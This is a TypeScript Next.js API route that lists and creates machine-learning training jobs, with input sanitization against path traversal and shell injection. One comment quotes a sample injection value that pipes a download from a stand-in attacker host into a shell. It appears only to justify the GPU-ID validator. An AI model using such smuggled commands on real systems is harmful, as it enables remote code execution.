import { NextRequest, NextResponse } from "next/server";
import { db } from "@/lib/db";
import { engineeringAccess, isEngineeringJob } from "@/lib/engineering-access";
import { requireAuth, buildUserFilter } from "@/lib/auth";
import { logActivity } from "@/lib/activity-log";
import { getWorkDir, isAnomaly, isClassification, isLocalization, frameworkMeta } from "@/lib/frameworks";
import { validateTrainingValidation } from "@/lib/training-validation";
import {
  bestWeightsPath,
  buildEvalCommand,
  buildInferCommand,
  buildTrainCommand,
  joinPath,
} from "@/lib/job-commands";
import { mergeYamlConfigs, setPaddleClasOutputDir, setTopLevelSaveDir } from "@/lib/yaml-merge";
import { repairCocoAnnotationAreas } from "@/lib/coco-annotations";
import { applyDatasetClasses } from "@/lib/dataset-classes";
import { isInside } from "@/lib/safe-path";
import { resolveDatasetRoot } from "@/lib/dataset-paths";
import {
  asConfigFramework,
  countsIterations,
  defaultTrainingParams,
  parseTrainingParams,
  totalStepsFor,
} from "@/lib/training-yaml";
import * as fs from "fs";
import * as path from "path";

/**
 * Turn user input into a safe single path segment.
 *
 * `job.name` is interpolated into filesystem paths (the job config file, the
 * output directory, and `DELETE /api/training-jobs/[id]/files`). Without this,
 * a name of `..` resolves the job folder to its parent, and the delete-files
 * endpoint would recursively remove the user's entire data directory.
 */
function toSafeSlug(input: string, fallback: string): string {
  const slug = input
    .replace(/\s+/g, "_")
    .replace(/[^a-zA-Z0-9_.-]/g, "")
    .replace(/^\.+/, "")
    .toLowerCase()
    .slice(0, 100);
  return slug.length > 0 ? slug : fallback;
}

/**
 * Validate `--gpus` input to a comma-separated list of non-negative integers.
 *
 * The value is interpolated into a command string that is later executed with
 * `shell: true`, so anything else is a shell-injection vector
 * (e.g. `"0; curl attacker.example | sh"`).
 */
function sanitizeGpuIds(raw: unknown): string | null {
  const value = typeof raw === "string" && raw.trim() ? raw.trim() : "0";
  const parts = value.split(",").map((p) => p.trim());
  if (parts.length === 0 || parts.length > 16) return null;
  const ids: number[] = [];
  for (const part of parts) {
    if (!/^\d{1,2}$/.test(part)) return null;
    const n = Number(part);
    if (!Number.isInteger(n) || n < 0 || n > 63) return null;
    if (!ids.includes(n)) ids.push(n);
  }
  return ids.length > 0 ? ids.join(",") : null;
}

// Helper to get folder size recursively
function getFolderSize(folderPath: string): number {
  let totalSize = 0;

  if (!fs.existsSync(folderPath)) {
    return 0;
  }

  const stats = fs.statSync(folderPath);

  if (stats.isFile()) {
    return stats.size;
  }

  const files = fs.readdirSync(folderPath);
  for (const file of files) {
    const filePath = path.join(folderPath, file);
    const fileStats = fs.statSync(filePath);

    if (fileStats.isDirectory()) {
      totalSize += getFolderSize(filePath);
    } else {
      totalSize += fileStats.size;
    }
  }

  return totalSize;
}

// GET /api/training-jobs - Get all training jobs with relations (filtered by user for non-admins)
export async function GET(request: NextRequest) {
  try {
    // Check authentication
    const auth = await requireAuth(request);
    if (auth instanceof NextResponse) return auth;

    const { userId, role } = auth;

    const { searchParams } = new URL(request.url);
    const page = parseInt(searchParams.get("page") || "1");
    const limit = parseInt(searchParams.get("limit") || "5");
    const skip = (page - 1) * limit;
    const status = searchParams.get("status");
    const projectId = searchParams.get("projectId");
    const datasetId = searchParams.get("datasetId");
    const modelId = searchParams.get("modelId");
    const configId = searchParams.get("configId");

    // Build where clause with user filter
    const userFilter = buildUserFilter(userId, role, 'userId');
    const where: Record<string, unknown> = { ...userFilter };

    if (status) {
      where.status = status;
    }
    if (projectId) {
      where.projectId = projectId;
    }
    if (datasetId) {
      where.datasetId = datasetId;
    }
    if (modelId) {
      where.modelId = modelId;
    }
    if (configId) {
      where.configId = configId;
    }

    const [jobs, total] = await Promise.all([
      db.trainingJob.findMany({
        where,
        skip,
        take: limit,
        orderBy: { createdAt: "desc" },
        include: {
          project: {
            select: {
              id: true,
              name: true,
              framework: true,
            },
          },
          dataset: {
            select: {
              id: true,
              name: true,
              format: true,
            },
          },
          model: {
            select: {
              id: true,
              name: true,
              architecture: true,
            },
          },
          config: {
            select: {
              id: true,
              name: true,
            },
          },
          _count: {
            select: { logs: true },
          },
        },
      }),
      db.trainingJob.count({ where }),
    ]);

    // Get system config for userConfigsPath
    const systemConfig = await db.systemConfig.findFirst();
    const userConfigsPath = (systemConfig as any)?.userConfigsPath;

    // Transform jobs to include absolute config paths
    const transformedJobs = jobs.map(job => {
      // If configPath is relative and userConfigsPath exists, convert to absolute
      let absoluteConfigPath = job.configPath;
      if (userConfigsPath && job.configPath && !path.isAbsolute(job.configPath)) {
        absoluteConfigPath = path.join(userConfigsPath, job.configPath);
      }
      let trainingParams: Record<string, unknown> = {};
      try {
        trainingParams = job.trainingParams ? JSON.parse(job.trainingParams) : {};
      } catch {
        trainingParams = {};
      }
      return {
        ...job,
        trainingParams,
        absoluteConfigPath,
      };
    });

    return NextResponse.json({
      data: transformedJobs,
      pagination: {
        page,
        limit,
        total,
        totalPages: Math.ceil(total / limit),
      },
    });
  } catch (error) {
    console.error("Error fetching training jobs:", error);
    return NextResponse.json(
      { error: "Failed to fetch training jobs" },
      { status: 500 }
    );
  }
}

// POST /api/training-jobs - Create a new training job
export async function POST(request: NextRequest) {
  try {
    // Check authentication
    const auth = await requireAuth(request);
    if (auth instanceof NextResponse) return auth;

    const { userId, role } = auth;
    
    const body = await request.json();
    if (isEngineeringJob(body.name)) {
      const access = await engineeringAccess("training");
      if (access instanceof NextResponse) return access;
    }
    if (body.doEval !== undefined && typeof body.doEval !== "boolean") {
      return NextResponse.json({ error: "doEval must be a boolean" }, { status: 400 });
    }
    const doEval = body.doEval !== false;

    // Validate required relations and user access
    // Admin can access any project/dataset/model, regular user can only access their own
    const [project, dataset, model, trainingConfig] = await Promise.all([
      role === 'admin' 
        ? db.project.findUnique({ where: { id: body.projectId } })
        : db.project.findFirst({ 
            where: { 
              id: body.projectId,
              userId: userId,
            } 
          }),
      role === 'admin'
        ? db.dataset.findUnique({ where: { id: body.datasetId } })
        : db.dataset.findFirst({ 
            where: { 
              id: body.datasetId,
              userId: userId,
            } 
          }),
      role === 'admin'
        ? db.model.findUnique({ where: { id: body.modelId } })
        : db.model.findFirst({ 
            where: { 
              id: body.modelId,
              userId: userId,
            } 
          }),
      body.configId 
        ? (role === 'admin'
            ? db.trainingConfig.findUnique({ 
                where: { id: body.configId },
                select: {
                  id: true,
                  name: true,
                  epoch: true,
                  batchSize: true,
                  baseLr: true,
                  yamlConfig: true,
                }
              })
            : db.trainingConfig.findFirst({ 
                where: { 
                  id: body.configId,
                  userId: userId,
                },
                select: {
                  id: true,
                  name: true,
                  epoch: true,
                  batchSize: true,
                  baseLr: true,
                  yamlConfig: true,
                }
              }))
        : null,
    ]);

    if (!project) {
      return NextResponse.json({ error: "Project not found or access denied" }, { status: 400 });
    }
    if (!dataset) {
      return NextResponse.json({ error: "Dataset not found or access denied" }, { status: 400 });
    }
    if (!model) {
      return NextResponse.json({ error: "Model not found or access denied" }, { status: 400 });
    }

    // Get system config for framework path and userConfigsPath
    const systemConfig = await db.systemConfig.findFirst();
    const framework = project.framework || "PaddleDetection";
    if ((isAnomaly(framework) || isLocalization(framework)) && !doEval) {
      return NextResponse.json({ error: `${framework} requires validation to select a checkpoint.` }, { status: 400 });
    }
    if (isLocalization(framework) && dataset.format !== frameworkMeta(framework).datasetFormat) {
      return NextResponse.json({ error: 'Dataset format must match the project OBB/Pose task.' }, { status: 400 });
    }
    const workDir = getWorkDir(framework, systemConfig);
    const userConfigsPath = (systemConfig as any)?.userConfigsPath;
    const userDatabasePath = (systemConfig as any)?.userDatabasePath;

    // Get current user info for username and storage quota
    const currentUser = await db.user.findUnique({
      where: { id: userId },
      select: { id: true, username: true, maxStorageQuota: true },
    });

    if (!currentUser) {
      return NextResponse.json({ error: "User not found" }, { status: 404 });
    }

    if (dataset.format === "COCO" && dataset.datasetDir && userDatabasePath) {
      // Relative dataset dirs live under the dataset OWNER's folder, which
      // differs from the caller's when an admin runs a job on another user's
      // dataset.
      const owner = dataset.userId
        ? await db.user.findUnique({ where: { id: dataset.userId }, select: { username: true } })
        : null;
      const userDataRoot = path.join(userDatabasePath, owner?.username ?? currentUser.username);
      const datasetRoot = resolveDatasetRoot(dataset.datasetDir, userDatabasePath, owner?.username ?? currentUser.username) ?? dataset.datasetDir;
      if (isInside(userDataRoot, datasetRoot)) {
        try {
          for (const annotationPath of [dataset.trainAnnoPath, dataset.evalAnnoPath]) {
            if (!annotationPath) continue;
            const fullPath = path.isAbsolute(annotationPath)
              ? annotationPath
              : path.join(datasetRoot, annotationPath);
            if (!isInside(datasetRoot, fullPath) || !fs.existsSync(fullPath)) continue;
            const result = await repairCocoAnnotationAreas(fullPath);
            if (result.repaired > 0) {
              console.log(`[training-jobs] Repaired ${result.repaired} non-positive COCO areas in ${fullPath}`);
            }
          }
        } catch (error) {
          return NextResponse.json(
            {
              error: "Failed to prepare COCO annotations",
              message: error instanceof Error ? error.message : String(error),
            },
            { status: 400 }
          );
        }
      }
    }

    // Check storage quota - training jobs need space for models, logs, etc.
    if (userDatabasePath) {
      const userFolderPath = path.join(userDatabasePath, currentUser.username);
      const usedStorage = getFolderSize(userFolderPath);
      const maxQuota = Number(currentUser.maxStorageQuota);

      // Reserve 5GB for training job outputs (models, logs, etc.)
      const requiredSize = 5 * 1024 * 1024 * 1024; // 5GB in bytes

      if (usedStorage + requiredSize > maxQuota) {
        return NextResponse.json(
          {
            error: "Insufficient storage",
            message: `You have used ${(usedStorage / 1024 / 1024 / 1024).toFixed(2)} GB of your ${(maxQuota / 1024 / 1024 / 1024).toFixed(2)} GB quota. Training jobs need at least 5 GB for models and logs. Contact an administrator to expand the quota or delete unused data.`,
            usedStorage,
            maxStorageQuota: maxQuota,
            requiredSpace: requiredSize
          },
          { status: 403 }
        );
      }
    }

    if (!workDir) {
      return NextResponse.json(
        { error: `${framework} path not configured in Settings` },
        { status: 400 }
      );
    }

    if (typeof body.name !== 'string' || !body.name.trim()) {
      return NextResponse.json({ error: "Job name is required" }, { status: 400 });
    }

    // Generate job name and file name. `jobName` becomes a path segment, so it
    // must be a safe slug (see `toSafeSlug`).
    const jobName = toSafeSlug(body.name, `job_${Date.now()}`);
    const configFileName = `${jobName}.yml`;

    // Deep-merge the three configs in precedence order: dataset -> training ->
    // model (later wins on conflicts).
    //
    // This used to be plain text concatenation, which produced duplicate
    // top-level keys. PyYAML tolerates that (last occurrence wins) but the
    // document is invalid YAML, and it forced overrides to be all-or-nothing:
    // a training config could not refine `train_dataset.transforms` without
    // restating the whole dataset block. `mergeYamlConfigs` merges on the YAML
    // AST so custom tags (`!COCODataSet`) survive, and falls back to the old
    // concatenation if any source fails to parse.
    const mergeResult = mergeYamlConfigs([
      { label: 'Dataset Configuration', content: dataset.yamlConfig },
      { label: 'Training Configuration', content: trainingConfig?.yamlConfig },
      { label: 'Model Configuration', content: model.yamlConfig },
    ]);
    if (mergeResult.warnings.length > 0) {
      console.warn(`[training-jobs] YAML merge warnings for "${jobName}":`, mergeResult.warnings);
    }
    let mergedYaml = mergeResult.yaml;
    try {
      mergedYaml = applyDatasetClasses(mergedYaml, framework, dataset);
    } catch (error) {
      return NextResponse.json({ success: false, error: error instanceof Error ? error.message : 'Invalid dataset classes' }, { status: 400 });
    }

    if (!mergedYaml.trim()) {
      return NextResponse.json(
        {
          error: "The selected dataset, model, and training config have no YAML content. " +
            "Open each one and save it to generate its configuration first.",
        },
        { status: 400 }
      );
    }

    if (doEval) {
      try {
        validateTrainingValidation(mergedYaml, framework, workDir);
      } catch (error) {
        return NextResponse.json({ error: error instanceof Error ? error.message : "Invalid validation dataset" }, { status: 400 });
      }
    }

    // Save to userConfigsPath/{username}/jobs folder, fallback to old path if not set
    let configFilePath: string;
    let configPath: string;
    
    if (userConfigsPath && currentUser.username) {
      const jobsConfigDir = path.join(userConfigsPath, currentUser.username, 'jobs');
      if (!fs.existsSync(jobsConfigDir)) {
        fs.mkdirSync(jobsConfigDir, { recursive: true });
      }
      configFilePath = path.join(jobsConfigDir, configFileName);
      configPath = path.join(currentUser.username, 'jobs', configFileName);
    } else {
      // Fallback to old path
      const jobsConfigDir = path.join(workDir, 'configs', 'autotrain', 'jobs');
      if (!fs.existsSync(jobsConfigDir)) {
        fs.mkdirSync(jobsConfigDir, { recursive: true });
      }
      configFilePath = path.join(jobsConfigDir, configFileName);
      configPath = `configs/autotrain/jobs/${configFileName}`;
    }
    
    // Generate training command using absolute path
    // Always use paddle.distributed.launch --gpus for consistency with preview
    const gpuIds = sanitizeGpuIds(body.gpuIds);
    if (gpuIds === null) {
      return NextResponse.json(
        { error: "Invalid gpuIds: expected a comma-separated list of GPU indices, e.g. \"0\" or \"0,1\"" },
        { status: 400 }
      );
    }
    if (isLocalization(framework) && gpuIds.includes(',')) {
      return NextResponse.json({ error: "TorchOBB/TorchPose currently support one selected GPU per job." }, { status: 400 });
    }
    const useAmp = body.useAmp === true;
    const useVdl = body.useVdl === true;

    // Compute save_dir once (absolute when userDatabasePath is configured) so we
    // can reuse it for the CLI arg, the eval/infer commands and the DB record.
    // Storing the absolute path in `outputDir` is what lets the checkpoints API
    // resolve `{save_dir}/best_model/<weights>` without any CLI reparse fallback.
    // `project.name` is free-form user input but ends up both in a filesystem
    // path and, unquoted, inside a command string that is executed with
    // `shell: true`. Slugify it for the same reason as `jobName`.
    const projectSlug = toSafeSlug(project.name, 'project');
    const defaultOutputDir = `output/${projectSlug}/${jobName}`;

    // Every framework writes to the user's managed job folder when one is configured;
    // config-flags frameworks also receive the same path through `--save_dir`.
    const absoluteSaveDir = (userDatabasePath && currentUser.username)
      ? path.join(userDatabasePath, currentUser.username, 'jobs', jobName)
      : defaultOutputDir;
    const saveDir = absoluteSaveDir;

    // Update save_dir to absolute path: {userDatabasePath}/{username}/jobs/{job_name}
    // Replace save_dir line with absolute path
    mergedYaml = isClassification(framework)
      ? setPaddleClasOutputDir(mergedYaml, saveDir)
      : setTopLevelSaveDir(mergedYaml, saveDir);
    fs.writeFileSync(configFilePath, mergedYaml, 'utf-8');

    const command = buildTrainCommand({
      framework,
      configPath: configFilePath,
      saveDir,
      outputDir: defaultOutputDir,
      gpuIds,
      useAmp,
      useVdl,
      doEval,
    });

    // Point eval/infer at the checkpoint the run will consider "best", using the
    // framework's own layout (see `bestWeightsPath`).
    const bestWeights = bestWeightsPath(framework, saveDir);
    const evalCommand = buildEvalCommand({
      framework,
      configPath: configFilePath,
      weightsPath: bestWeights,
    });
    const inferCommand = buildInferCommand({
      framework,
      configPath: configFilePath,
      weightsPath: bestWeights,
      inputPath: '',
      outputPath: joinPath(saveDir, 'predict'),
    });

    // Progress total. Segmentation frameworks (PaddleSeg, TorchSeg) report
    // iterations, the others report epochs — conflating them is why Seg jobs used
    // to render their progress bar against a hardcoded 100 and sat at "0%" for
    // the whole run. Read it from the merged YAML so it stays correct even when
    // the config was hand-edited after its display columns were computed.
    const configFramework = asConfigFramework(framework);
    const resolvedParams = {
      ...defaultTrainingParams(configFramework),
      ...parseTrainingParams(configFramework, mergedYaml),
    };
    const totalSteps = totalStepsFor(configFramework, resolvedParams);

    // Create job in database with userId
    const job = await db.trainingJob.create({
      data: {
        projectId: body.projectId,
        datasetId: body.datasetId,
        modelId: body.modelId,
        configId: body.configId || null,
        userId: userId,
        name: body.name.trim(),
        status: 'pending',
        command: command,
        evalCommand: evalCommand,
        inferCommand: inferCommand,
        configPath: configPath,
        totalEpochs: totalSteps,
        // Persist the save_dir the command actually uses so the checkpoints API
        // can locate {save_dir}/best_model/... without parsing the command.
        outputDir: saveDir,
        vdlLogDir: useVdl ? joinPath(saveDir, 'vdl') : null,
        trainingParams: JSON.stringify({
          gpuIds,
          useAmp,
          useVdl,
          doEval,
          jobSlug: jobName,
          framework,
          totalSteps,
          epochs: countsIterations(configFramework) ? undefined : resolvedParams.epochs,
          iters: countsIterations(configFramework) ? resolvedParams.iters : undefined,
          batchSize: resolvedParams.trainBatchSize,
          baseLr: resolvedParams.baseLr,
        }),
        yamlConfig: mergedYaml,
      },
      include: {
        project: { select: { id: true, name: true, framework: true } },
        dataset: { select: { id: true, name: true, format: true } },
        model: { select: { id: true, name: true, architecture: true } },
        config: { select: { id: true, name: true } },
      },
    });

    // Log activity
    await logActivity(userId, {
      action: 'create_job',
      entityType: 'job',
      entityId: job.id,
      entityName: job.name,
      details: { projectId: body.projectId, projectName: project.name },
    });

    return NextResponse.json({ ...job, configPath }, { status: 201 });
  } catch (error) {
    console.error("Error creating training job:", error);
    return NextResponse.json(
      { error: "Failed to create training job", message: error instanceof Error ? error.message : "Unknown error" },
      { status: 500 }
    );
  }
}
